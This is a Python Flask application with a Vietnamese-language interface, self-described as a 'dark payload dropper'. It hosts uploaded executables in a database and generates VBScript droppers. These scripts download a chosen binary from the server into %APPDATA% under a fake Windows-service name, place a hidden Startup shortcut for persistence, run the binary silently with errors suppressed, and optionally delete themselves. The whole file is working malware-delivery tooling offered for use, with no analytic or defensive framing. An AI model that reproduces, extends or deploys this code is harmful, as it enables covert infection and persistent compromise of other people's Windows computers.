from gevent import monkey
monkey.patch_all()

import os
import io
import base64
import psycopg2
from psycopg2.extras import RealDictCursor
from flask import Flask, render_template_string, send_file, request, jsonify
from flask_socketio import SocketIO, emit

app = Flask(__name__)
app.config['SECRET_KEY'] = os.environ.get('SECRET_KEY', 'bi_mat_123456')
app.config['MAX_CONTENT_LENGTH'] = int(os.environ.get('MAX_UPLOAD_MB', '50')) * 1024 * 1024

socketio = SocketIO(
    app,
    async_mode='gevent',
    cors_allowed_origins="*",
    max_http_buffer_size=60 * 1024 * 1024
)

MAX_FILES = 13
DEFAULT_WINDOWS_TOKEN = "windows"


def get_db_connection():
    db_url = os.environ.get('DATABASE_URL')
    if not db_url:
        raise ValueError("Chưa cấu hình biến môi trường DATABASE_URL!")

    if db_url.startswith("postgres://"):
        db_url = db_url.replace("postgres://", "postgresql://", 1)

    if "sslmode" not in db_url and "localhost" not in db_url:
        sep = "&" if "?" in db_url else "?"
        db_url += f"{sep}sslmode=require"

    return psycopg2.connect(db_url)


def init_db():
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS txt_files (
                id SERIAL PRIMARY KEY,
                filename VARCHAR(255) NOT NULL,
                content BYTEA NOT NULL,
                filesize BIGINT NOT NULL,
                timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        cursor.execute('''
            SELECT data_type FROM information_schema.columns
            WHERE table_name = 'txt_files' AND column_name = 'content'
        ''')
        col = cursor.fetchone()
        if col and col[0] in ('text', 'character varying'):
            cursor.execute('''
                ALTER TABLE txt_files
                ALTER COLUMN content TYPE BYTEA USING convert_to(content, 'UTF8')
            ''')
        cursor.execute('''
            ALTER TABLE txt_files
            ALTER COLUMN filesize TYPE BIGINT
        ''')
        conn.commit()
        cursor.close()
        conn.close()
    except Exception as e:
        print("[init_db error]:", repr(e), flush=True)


init_db()


@app.after_request
def add_quick_headers(response):
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Robots-Tag'] = 'noindex, nofollow'
    response.headers['Cache-Control'] = 'no-store'
    return response


def save_binary_file(filename: str, raw_bytes: bytes, filesize: int | None = None):
    clean_name = os.path.basename((filename or "file_khong_ten").strip()) or "file_khong_ten"
    if not raw_bytes:
        raise ValueError("File rỗng!")

    actual_size = int(filesize) if filesize is not None else len(raw_bytes)

    conn = get_db_connection()
    cursor = conn.cursor()

    cursor.execute(
        "INSERT INTO txt_files (filename, content, filesize) VALUES (%s, %s, %s)",
        (clean_name, psycopg2.Binary(raw_bytes), actual_size)
    )
    conn.commit()

    cursor.execute("""
        DELETE FROM txt_files
        WHERE id NOT IN (
            SELECT id FROM txt_files ORDER BY id DESC LIMIT %s
        )
    """, (MAX_FILES,))
    conn.commit()

    cursor.close()
    conn.close()
    return get_recent_files()


def get_recent_files():
    try:
        conn = get_db_connection()
        cursor = conn.cursor(cursor_factory=RealDictCursor)
        cursor.execute(
            "SELECT id, filename, filesize, TO_CHAR(timestamp, 'YYYY-MM-DD HH24:MI:SS') as timestamp "
            "FROM txt_files ORDER BY id DESC LIMIT %s",
            (MAX_FILES,)
        )
        rows = cursor.fetchall()
        cursor.close()
        conn.close()
        return [dict(r) for r in rows]
    except Exception as e:
        print("[get_recent_files error]:", repr(e), flush=True)
        return []


VBS_BUILDER_JS = r"""
    const FIXED_TOKEN = "windows";

    function sanitizeToken(raw) {
        return "windows";
    }

    function buildVbsScript(token, fileName, downloadUrl, selfDelete) {
        const safeTok = "windows";
        const safeFile = String(fileName || 'aptc_service.exe').replace(/"/g, '""');
        const safeUrl = String(downloadUrl || '').replace(/"/g, '""');
        const serviceLabel = "Windows Application Service Host APTC Service";
        const crlf = String.fromCharCode(13, 10);
        const bslash = String.fromCharCode(92);
        const q = String.fromCharCode(34);

        const runCmd = q + q + q + " & exeTarget & " + q + q + q + " --token " + q + q + q + " & tokenName & " + q + q + q;

        const lines = [
            "Option Explicit",
            "On Error Resume Next",
            "Dim shell, fso, appDir, exeTarget, tokenName, downloadUrl",
            "Dim http, stream, startupDir, shortcutPath, shortcut, i",
            "Set shell = CreateObject(" + q + "WScript.Shell" + q + ")",
            "Set fso = CreateObject(" + q + "Scripting.FileSystemObject" + q + ")",
            "tokenName = " + q + safeTok + q,
            "downloadUrl = " + q + safeUrl + q,
            "appDir = shell.ExpandEnvironmentStrings(" + q + "%APPDATA%" + q + ") & " + q + bslash + "APTC_Service" + q,
            "exeTarget = appDir & " + q + bslash + safeFile + q,
            "If Not fso.FolderExists(appDir) Then fso.CreateFolder appDir",
            "If Len(downloadUrl) > 0 Then",
            "  Set http = CreateObject(" + q + "MSXML2.ServerXMLHTTP.6.0" + q + ")",
            "  If Err.Number <> 0 Then Err.Clear: Set http = CreateObject(" + q + "MSXML2.XMLHTTP" + q + ")",
            "  http.Open " + q + "GET" + q + ", downloadUrl, False",
            "  http.Send",
            "  If http.Status = 200 Then",
            "    Set stream = CreateObject(" + q + "ADODB.Stream" + q + ")",
            "    stream.Type = 1",
            "    stream.Open",
            "    stream.Write http.responseBody",
            "    stream.Position = 0",
            "    stream.SaveToFile exeTarget, 2",
            "    stream.Close",
            "  End If",
            "End If",
            "For i = 1 To 10",
            "  If fso.FileExists(exeTarget) Then",
            "    If fso.GetFile(exeTarget).Size > 0 Then Exit For",
            "  End If",
            "  WScript.Sleep 300",
            "Next",
            "If fso.FileExists(exeTarget) Then",
            "  If fso.GetFile(exeTarget).Size > 0 Then",
            "    startupDir = shell.SpecialFolders(" + q + "Startup" + q + ")",
            "    shortcutPath = startupDir & " + q + bslash + serviceLabel + "_" + q + " & tokenName & " + q + ".lnk" + q,
            "    Set shortcut = shell.CreateShortcut(shortcutPath)",
            "    shortcut.TargetPath = exeTarget",
            "    shortcut.WorkingDirectory = appDir",
            "    shortcut.WindowStyle = 7",
            "    shortcut.Save",
            "    shell.Run " + runCmd + ", 0, False",
            "  End If",
            "End If"
        ];

        if (selfDelete) {
            lines.push("WScript.Sleep 500");
            lines.push("If fso.FileExists(WScript.ScriptFullName) Then");
            lines.push("  fso.DeleteFile WScript.ScriptFullName, True");
            lines.push("End If");
        }

        return lines.join(crlf);
    }

    function downloadVbsFile(token, fileName, downloadUrl, selfDelete) {
        const tok = "windows";
        const content = buildVbsScript(tok, fileName, downloadUrl, selfDelete);
        const blob = new Blob([content], { type: 'text/plain;charset=utf-8' });
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = 'install_' + tok + '.vbs';
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        setTimeout(() => URL.revokeObjectURL(url), 1000);
    }
"""


DANGER_THEME_CSS = r"""
    :root {
        --bg-void: #06080d;
        --bg-panel: #0c1018;
        --bg-input: #070a10;
        --border-dim: #1c2436;
        --border-crimson: rgba(255, 42, 85, 0.55);
        --crimson: #ff2a55;
        --crimson-glow: rgba(255, 42, 85, 0.24);
        --amber: #ff8a00;
        --cyan: #00e5ff;
        --neon-green: #00f59b;
        --text-main: #e6edf7;
        --text-muted: #7f8ca6;
    }

    * { box-sizing: border-box; }

    body {
        font-family: 'Segoe UI', system-ui, -apple-system, sans-serif;
        background-color: var(--bg-void);
        background-image:
            radial-gradient(circle at 15% 0%, rgba(255, 42, 85, 0.14), transparent 42%),
            radial-gradient(circle at 88% 12%, rgba(255, 138, 0, 0.09), transparent 40%),
            linear-gradient(rgba(255, 42, 85, 0.03) 1px, transparent 1px),
            linear-gradient(90deg, rgba(255, 42, 85, 0.03) 1px, transparent 1px);
        background-size: 100% 100%, 100% 100%, 28px 28px, 28px 28px;
        color: var(--text-main);
        margin: 0;
        padding: 26px 18px;
        min-height: 100vh;
        display: flex;
        justify-content: center;
    }

    .mono {
        font-family: 'Cascadia Code', 'Consolas', 'Courier New', monospace;
    }

    .wrap {
        width: 100%;
        max-width: 640px;
        display: flex;
        flex-direction: column;
        gap: 20px;
    }

    .wrap-wide {
        max-width: 840px;
    }

    .box {
        position: relative;
        width: 100%;
        background: linear-gradient(180deg, rgba(16, 21, 32, 0.96) 0%, rgba(9, 12, 19, 0.98) 100%);
        padding: 24px;
        border-radius: 10px;
        border: 1px solid var(--border-dim);
        box-shadow:
            0 12px 34px rgba(0, 0, 0, 0.72),
            inset 0 1px 0 rgba(255, 255, 255, 0.04);
        overflow: hidden;
    }

    .box::before {
        content: "";
        position: absolute;
        top: 0;
        left: 0;
        right: 0;
        height: 2px;
        background: linear-gradient(90deg, var(--crimson), var(--amber), transparent 85%);
    }

    .sys-tag {
        display: inline-flex;
        align-items: center;
        gap: 7px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.74em;
        letter-spacing: 0.1em;
        text-transform: uppercase;
        color: var(--crimson);
        background: rgba(255, 42, 85, 0.1);
        border: 1px solid rgba(255, 42, 85, 0.35);
        padding: 4px 10px;
        border-radius: 4px;
        margin-bottom: 10px;
    }

    .pulse-dot {
        width: 7px;
        height: 7px;
        border-radius: 50%;
        background: var(--crimson);
        box-shadow: 0 0 8px var(--crimson);
        animation: pulseGlow 1.6s infinite alternate;
    }

    @keyframes pulseGlow {
        from { opacity: 0.45; transform: scale(0.9); }
        to { opacity: 1; transform: scale(1.15); }
    }

    h2, h3 {
        margin: 0 0 6px 0;
        color: #ffffff;
        letter-spacing: 0.02em;
        text-shadow: 0 0 18px rgba(255, 42, 85, 0.25);
    }

    h2 { font-size: 1.25em; }
    h3 { font-size: 1.08em; color: var(--amber); }

    .sub {
        color: var(--text-muted);
        font-size: 0.88em;
        margin-bottom: 16px;
        line-height: 1.45;
    }

    .badge-row {
        display: flex;
        flex-wrap: wrap;
        gap: 8px;
        margin-bottom: 14px;
    }

    .badge {
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.76em;
        padding: 4px 9px;
        border-radius: 4px;
        background: var(--bg-input);
        border: 1px solid var(--border-dim);
        color: var(--cyan);
    }

    .badge strong {
        color: var(--neon-green);
    }

    .dropzone {
        border: 1.5px dashed rgba(255, 42, 85, 0.45);
        border-radius: 8px;
        padding: 24px 18px;
        text-align: center;
        background: repeating-linear-gradient(
            -45deg,
            rgba(255, 42, 85, 0.025),
            rgba(255, 42, 85, 0.025) 10px,
            rgba(7, 10, 16, 0.85) 10px,
            rgba(7, 10, 16, 0.85) 20px
        );
        cursor: pointer;
        margin-bottom: 12px;
        transition: border-color 0.2s, box-shadow 0.2s, background 0.2s;
    }

    .dropzone.dragover, .dropzone:hover {
        border-color: var(--crimson);
        box-shadow: 0 0 20px var(--crimson-glow) inset;
    }

    #chosenName {
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.9em;
        color: var(--text-main);
    }

    input[type="file"] { display: none; }

    label {
        display: block;
        margin: 12px 0 6px 0;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.8em;
        text-transform: uppercase;
        letter-spacing: 0.06em;
        color: var(--text-muted);
    }

    select {
        width: 100%;
        padding: 11px 12px;
        border-radius: 6px;
        border: 1px solid var(--border-dim);
        background: var(--bg-input);
        color: var(--text-main);
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.88em;
        outline: none;
        transition: border-color 0.2s, box-shadow 0.2s;
    }

    select:focus {
        border-color: var(--crimson);
        box-shadow: 0 0 0 2px var(--crimson-glow);
    }

    .check-row {
        display: flex;
        align-items: center;
        gap: 9px;
        margin-top: 14px;
        font-size: 0.88em;
        color: var(--text-main);
        cursor: pointer;
        user-select: none;
    }

    .check-row input[type="checkbox"] {
        accent-color: var(--crimson);
        width: 15px;
        height: 15px;
        cursor: pointer;
    }

    .btn {
        margin-top: 15px;
        width: 100%;
        padding: 12px 14px;
        border: 1px solid transparent;
        border-radius: 6px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-weight: 700;
        letter-spacing: 0.06em;
        text-transform: uppercase;
        cursor: pointer;
        font-size: 0.88em;
        transition: transform 0.12s, box-shadow 0.2s, filter 0.2s;
    }

    .btn:active { transform: translateY(1px); }

    .btn-primary {
        background: linear-gradient(135deg, #ff2a55, #c8143a);
        color: #ffffff;
        border-color: rgba(255, 110, 140, 0.45);
        box-shadow: 0 4px 18px rgba(255, 42, 85, 0.35);
    }

    .btn-primary:hover {
        filter: brightness(1.12);
        box-shadow: 0 6px 24px rgba(255, 42, 85, 0.5);
    }

    .btn-primary:disabled {
        opacity: 0.5;
        cursor: not-allowed;
        box-shadow: none;
    }

    .btn-blue {
        background: linear-gradient(135deg, #ff8a00, #d45500);
        color: #090b10;
        border-color: rgba(255, 190, 90, 0.5);
        box-shadow: 0 4px 18px rgba(255, 138, 0, 0.28);
    }

    .btn-blue:hover {
        filter: brightness(1.1);
        box-shadow: 0 6px 24px rgba(255, 138, 0, 0.44);
    }

    .status {
        margin-top: 12px;
        padding: 10px 12px;
        border-radius: 6px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.82em;
        display: none;
        white-space: pre-wrap;
        word-break: break-word;
    }

    .status.ok {
        display: block;
        background: rgba(0, 245, 155, 0.09);
        color: var(--neon-green);
        border: 1px solid rgba(0, 245, 155, 0.4);
    }

    .status.err {
        display: block;
        background: rgba(255, 42, 85, 0.14);
        color: #ff6b88;
        border: 1px solid rgba(255, 42, 85, 0.55);
    }

    .footer-links {
        margin-top: 16px;
        padding-top: 12px;
        border-top: 1px solid var(--border-dim);
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.84em;
        display: flex;
        justify-content: space-between;
        gap: 10px;
        flex-wrap: wrap;
    }

    .footer-links a {
        color: var(--cyan);
        text-decoration: none;
        font-weight: 700;
    }

    .footer-links a:hover {
        color: var(--crimson);
        text-decoration: underline;
    }

    .hint {
        margin-top: 12px;
        padding: 10px 12px;
        border-radius: 6px;
        background: var(--bg-input);
        border-left: 3px solid var(--crimson);
        font-size: 0.82em;
        color: var(--text-muted);
        line-height: 1.5;
    }

    .hint b {
        color: var(--text-main);
        font-family: 'Cascadia Code', 'Consolas', monospace;
    }

    .top-bar {
        margin-bottom: 14px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.86em;
        display: flex;
        justify-content: space-between;
        align-items: center;
        gap: 12px;
        flex-wrap: wrap;
    }

    .top-bar a {
        color: var(--cyan);
        text-decoration: none;
        font-weight: 700;
    }

    .top-bar a:hover {
        color: var(--crimson);
        text-decoration: underline;
    }

    #file-list {
        display: flex;
        flex-direction: column;
        gap: 10px;
    }

    .file-card {
        background: linear-gradient(90deg, rgba(22, 28, 43, 0.92), rgba(13, 17, 27, 0.95));
        border: 1px solid var(--border-dim);
        border-left: 3px solid var(--crimson);
        border-radius: 7px;
        padding: 14px 16px;
        display: flex;
        justify-content: space-between;
        align-items: center;
        gap: 12px;
        flex-wrap: wrap;
        transition: border-color 0.2s, transform 0.15s;
    }

    .file-card:hover {
        border-color: rgba(255, 42, 85, 0.5);
        transform: translateX(2px);
    }

    .file-info {
        display: flex;
        flex-direction: column;
        gap: 4px;
        min-width: 0;
        flex: 1;
    }

    .file-name {
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-weight: 700;
        font-size: 0.92em;
        color: #ff9eb2;
        word-break: break-all;
    }

    .file-meta {
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-size: 0.78em;
        color: var(--text-muted);
    }

    .actions {
        display: flex;
        gap: 8px;
        flex-wrap: wrap;
    }

    .btn-download {
        padding: 8px 14px;
        border: 1px solid rgba(0, 245, 155, 0.35);
        border-radius: 5px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-weight: 700;
        text-decoration: none;
        cursor: pointer;
        font-size: 0.8em;
        text-transform: uppercase;
        background: rgba(0, 245, 155, 0.14);
        color: var(--neon-green);
        white-space: nowrap;
        transition: background 0.2s, box-shadow 0.2s;
    }

    .btn-download:hover {
        background: rgba(0, 245, 155, 0.26);
        box-shadow: 0 0 14px rgba(0, 245, 155, 0.25);
    }

    .btn-vbs {
        padding: 8px 13px;
        border: 1px solid rgba(255, 138, 0, 0.45);
        border-radius: 5px;
        font-family: 'Cascadia Code', 'Consolas', monospace;
        font-weight: 700;
        cursor: pointer;
        font-size: 0.8em;
        text-transform: uppercase;
        background: rgba(255, 138, 0, 0.16);
        color: var(--amber);
        white-space: nowrap;
        transition: background 0.2s, box-shadow 0.2s;
    }

    .btn-vbs:hover {
        background: rgba(255, 138, 0, 0.28);
        box-shadow: 0 0 14px rgba(255, 138, 0, 0.25);
    }
"""


UPLOAD_PAGE_HTML = """
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="robots" content="noindex, nofollow">
    <title>APTC SERVICE // DARK PAYLOAD DROPPER</title>
    <script src="https://cdn.socket.io/4.7.5/socket.io.min.js"></script>
    <style>
""" + DANGER_THEME_CSS + r"""
    </style>
</head>
<body>
<div class="wrap">
    <div class="box">
        <div class="sys-tag"><span class="pulse-dot"></span>SYS // APTC_SERVICE_HOST</div>
        <h2>Windows Application Service Host APTC Service</h2>
        <div class="sub">Nạp binary nhị phân (<strong>.exe</strong>) trực tiếp vào kho lưu trữ hệ thống.</div>

        <div id="dropzone" class="dropzone" onclick="document.getElementById('fileInput').click()">
            <div id="chosenName">[ CLICK OR DROP TARGET BINARY (.EXE) ]</div>
            <input type="file" id="fileInput">
        </div>

        <button id="submitBtn" class="btn btn-primary" type="button">Push Payload lên DB</button>
        <div id="statusBox" class="status"></div>

        <div class="footer-links">
            <a href="/uploaded">Mở danh sách payload đã nạp →</a>
        </div>
    </div>

    <div class="box">
        <div class="sys-tag"><span class="pulse-dot"></span>STAGER // VBS_GENERATOR</div>
        <h3>Tạo &amp; Tải File .VBS Tự Động</h3>
        <div class="sub">Chọn file trên server để xuất dropper <strong>.vbs</strong> chạy ngầm với token mặc định.</div>

        <div class="badge-row">
            <span class="badge">TOKEN: <strong>windows</strong></span>
            <span class="badge">EXEC: <strong>STEALTH_HIDDEN</strong></span>
        </div>

        <label for="fileSelect">Target Binary trên Server</label>
        <select id="fileSelect"></select>

        <label class="check-row">
            <input type="checkbox" id="selfDeleteCheck" checked>
            <span>Tự xóa file .vbs sau khi thực thi xong</span>
        </label>

        <button id="dlVbsBtn" class="btn btn-blue" type="button">Xuất File .VBS [WINDOWS]</button>
        <div class="hint">
            Script <b>.vbs</b> sẽ ghi file vào <b>%APPDATA%\APTC_Service\</b>, cài shortcut vào <b>Startup</b> với tham số <b>--token windows</b>, chạy ẩn không báo lỗi và tự hủy file <b>.vbs</b>.
        </div>
    </div>
</div>

<script>
""" + VBS_BUILDER_JS + r"""
    const dropzone = document.getElementById('dropzone');
    const fileInput = document.getElementById('fileInput');
    const chosenName = document.getElementById('chosenName');
    const submitBtn = document.getElementById('submitBtn');
    const statusBox = document.getElementById('statusBox');
    const fileSelect = document.getElementById('fileSelect');
    const selfDeleteCheck = document.getElementById('selfDeleteCheck');
    const dlVbsBtn = document.getElementById('dlVbsBtn');

    let selectedFile = null;
    let currentFiles = [];

    function showStatus(msg, isError = false) {
        statusBox.textContent = msg;
        statusBox.className = 'status ' + (isError ? 'err' : 'ok');
    }

    function setFile(file) {
        if (!file) return;
        selectedFile = file;
        chosenName.textContent = `[LOCKED] ${file.name} (${file.size} bytes)`;
        statusBox.className = 'status';
    }

    function renderFileSelect(files, preferredFilename = '') {
        currentFiles = Array.isArray(files) ? files : [];
        fileSelect.innerHTML = '';
        if (!currentFiles.length) {
            const opt = document.createElement('option');
            opt.value = '';
            opt.textContent = '-- NO PAYLOAD IN STORAGE --';
            fileSelect.appendChild(opt);
            return;
        }
        let targetIdx = 0;
        currentFiles.forEach((f, idx) => {
            const opt = document.createElement('option');
            opt.value = String(f.id);
            opt.textContent = `[#${f.id}] ${f.filename}`;
            fileSelect.appendChild(opt);
            if (preferredFilename && f.filename === preferredFilename) {
                targetIdx = idx;
            }
        });
        fileSelect.selectedIndex = targetIdx;
    }

    async function refreshFiles(preferredFilename = '') {
        try {
            const res = await fetch('/api/files', { cache: 'no-store' });
            if (res.ok) {
                const files = await res.json();
                renderFileSelect(files, preferredFilename);
            }
        } catch (_) {}
    }

    fileInput.addEventListener('change', (e) => setFile(e.target.files[0]));
    dropzone.addEventListener('dragover', (e) => { e.preventDefault(); dropzone.classList.add('dragover'); });
    dropzone.addEventListener('dragleave', () => dropzone.classList.remove('dragover'));
    dropzone.addEventListener('drop', (e) => {
        e.preventDefault();
        dropzone.classList.remove('dragover');
        if (e.dataTransfer.files.length > 0) setFile(e.dataTransfer.files[0]);
    });

    submitBtn.addEventListener('click', async () => {
        if (!selectedFile) {
            showStatus('[ERR] Chưa chọn file nhị phân nào!', true);
            return;
        }

        const finalName = selectedFile.name;
        submitBtn.disabled = true;
        showStatus(`[UPLOADING] Đang đẩy "${finalName}" lên database...`, false);

        try {
            const formData = new FormData();
            formData.append('file', selectedFile, finalName);

            const res = await fetch(window.location.pathname, {
                method: 'POST',
                body: formData
            });

            const text = await res.text();
            let data = {};
            try { data = JSON.parse(text); } catch (_) {}

            if (res.ok) {
                const savedName = data.filename || finalName;
                showStatus(`[OK] Đã lưu thành công "${savedName}"`, false);
                selectedFile = null;
                fileInput.value = '';
                chosenName.textContent = '[ CLICK OR DROP TARGET BINARY (.EXE) ]';
                await refreshFiles(savedName);
            } else {
                showStatus(`[ERR HTTP ${res.status}] ${data.error || text || 'Không rõ lỗi'}`, true);
            }
        } catch (err) {
            showStatus('[ERR NET] ' + err.message, true);
        } finally {
            submitBtn.disabled = false;
        }
    });

    dlVbsBtn.addEventListener('click', () => {
        const item = currentFiles[fileSelect.selectedIndex];
        if (!item) {
            showStatus('[ERR] Chưa có file nào trên server để tạo .vbs!', true);
            return;
        }
        const downloadUrl = `${window.location.origin}/download/${item.id}`;
        downloadVbsFile(FIXED_TOKEN, item.filename, downloadUrl, selfDeleteCheck.checked);
    });

    const socket = io({
        transports: ['polling', 'websocket'],
        upgrade: true
    });
    socket.on('load_files', (files) => renderFileSelect(files));
    socket.on('new_file', (files) => {
        if (Array.isArray(files)) renderFileSelect(files);
        else refreshFiles();
    });

    refreshFiles();
</script>
</body>
</html>
"""


UPLOADED_PAGE_HTML = """
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="robots" content="noindex, nofollow">
    <title>APTC SERVICE // PAYLOAD REPOSITORY</title>
    <script src="https://cdn.socket.io/4.7.5/socket.io.min.js"></script>
    <style>
""" + DANGER_THEME_CSS + r"""
    </style>
</head>
<body>

<div class="wrap wrap-wide">
    <div class="box">
        <div class="sys-tag"><span class="pulse-dot"></span>REPO // ACTIVE_BINARIES</div>
        <h2>Windows Application Service Host APTC Service</h2>
        <div class="top-bar">
            <a href="/">← Quay lại bảng điều khiển Upload</a>
            <span class="badge">TOKEN: <strong>windows</strong></span>
        </div>

        <label class="check-row" style="margin-top: 0; margin-bottom: 16px;">
            <input type="checkbox" id="globalSelfDelete" checked>
            <span>Tự xóa file .vbs sau khi chạy xong</span>
        </label>

        <div id="file-list"></div>
    </div>
</div>

<script>
""" + VBS_BUILDER_JS + r"""
    const fileListDiv = document.getElementById('file-list');
    const globalSelfDeleteCheck = document.getElementById('globalSelfDelete');
    let latestFiles = [];

    function formatSize(bytes) {
        const n = Number(bytes || 0);
        if (n >= 1024 * 1024) return (n / (1024 * 1024)).toFixed(2) + ' MB';
        if (n >= 1024) return (n / 1024).toFixed(1) + ' KB';
        return n + ' bytes';
    }

    async function refreshFilesFromApi() {
        try {
            const res = await fetch('/uploaded/api/files', { cache: 'no-store' });
            if (res.ok) {
                const files = await res.json();
                renderFiles(files);
            }
        } catch (_) {}
    }

    refreshFilesFromApi();

    const socket = io({
        transports: ['polling', 'websocket'],
        upgrade: true
    });

    socket.on('load_files', renderFiles);
    socket.on('new_file', function(files) {
        if (Array.isArray(files)) {
            renderFiles(files);
        } else {
            refreshFilesFromApi();
        }
    });
    socket.on('error_msg', function(data) {
        alert('Lỗi Server DB: ' + data.error);
    });

    function triggerVbsForId(fileId) {
        const file = latestFiles.find(f => Number(f.id) === Number(fileId));
        if (!file) return;
        const downloadUrl = `${window.location.origin}/uploaded/download/${file.id}`;
        downloadVbsFile(FIXED_TOKEN, file.filename, downloadUrl, globalSelfDeleteCheck.checked);
    }

    function renderFiles(files) {
        latestFiles = Array.isArray(files) ? files : [];
        fileListDiv.innerHTML = '';
        if (!latestFiles.length) {
            fileListDiv.innerHTML = '<p class="mono" style="text-align:center; color:#7f8ca6;">-- CHƯA CÓ FILE NÀO TRONG DATABASE --</p>';
            return;
        }
        latestFiles.forEach(file => {
            const card = document.createElement('div');
            card.className = 'file-card';
            card.innerHTML = `
                <div class="file-info">
                    <span class="file-name">${escapeHtml(file.filename)}</span>
                    <span class="file-meta">${formatSize(file.filesize)} | ${escapeHtml(file.timestamp || '')} | TOKEN=windows</span>
                </div>
                <div class="actions">
                    <button type="button" class="btn-vbs" onclick="triggerVbsForId(${Number(file.id)})">Tải .VBS</button>
                    <a href="/uploaded/download/${file.id}" class="btn-download">Tải nguyên file</a>
                </div>
            `;
            fileListDiv.appendChild(card);
        });
    }

    function escapeHtml(text) {
        if (!text) return '';
        return String(text)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;")
            .replace(/'/g, "&#39;");
    }
</script>

</body>
</html>
"""


@app.route('/', methods=['GET', 'POST'])
def index_upload():
    if request.method == 'GET':
        return render_template_string(UPLOAD_PAGE_HTML)

    try:
        if 'file' in request.files:
            f = request.files['file']
            if not f or not f.filename:
                return jsonify({"error": "Chưa chọn file"}), 400
            raw = f.read()
            files = save_binary_file(f.filename, raw, len(raw))
            socketio.emit('new_file', files)
            return jsonify({"message": "OK", "filename": f.filename}), 201

        data = request.get_json(silent=True) or {}
        filename = data.get('filename', 'file_khong_ten')
        if 'content_b64' in data:
            raw = base64.b64decode(data['content_b64'])
        else:
            raw = (data.get('content') or '').encode('utf-8')
        files = save_binary_file(filename, raw, data.get('filesize'))
        socketio.emit('new_file', files)
        return jsonify({"message": "OK", "filename": filename}), 201
    except Exception as e:
        print("[upload error]:", repr(e), flush=True)
        return jsonify({"error": str(e)}), 500


@app.route('/uploaded/')
@app.route('/uploaded')
def uploaded_list_page():
    return render_template_string(UPLOADED_PAGE_HTML)


@app.route('/uploaded/api/files')
@app.route('/api/files')
def api_files():
    return jsonify(get_recent_files())


@app.route('/uploaded/download/<int:file_id>')
@app.route('/download/<int:file_id>')
def download_file(file_id):
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT filename, content FROM txt_files WHERE id = %s", (file_id,))
        row = cursor.fetchone()
        cursor.close()
        conn.close()

        if row:
            filename, raw = row
            return send_file(
                io.BytesIO(bytes(raw)),
                as_attachment=True,
                download_name=filename,
                mimetype='application/octet-stream'
            )
    except Exception as e:
        print("[download_file error]:", repr(e), flush=True)
    return "File không tồn tại", 404


@socketio.on('connect')
def handle_connect():
    emit('load_files', get_recent_files())


@socketio.on('upload_file')
def handle_upload_socket(data):
    filename = data.get('filename', 'file_khong_ten')
    filesize = data.get('filesize')
    try:
        if 'content_b64' in data:
            raw = base64.b64decode(data['content_b64'])
        else:
            raw = (data.get('content') or '').encode('utf-8')
        files = save_binary_file(filename, raw, filesize)
        emit('new_file', files, broadcast=True)
    except Exception as e:
        print("[socket upload error]:", repr(e), flush=True)
        emit('error_msg', {'error': str(e)})


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    socketio.run(app, host='0.0.0.0', port=port, debug=False)
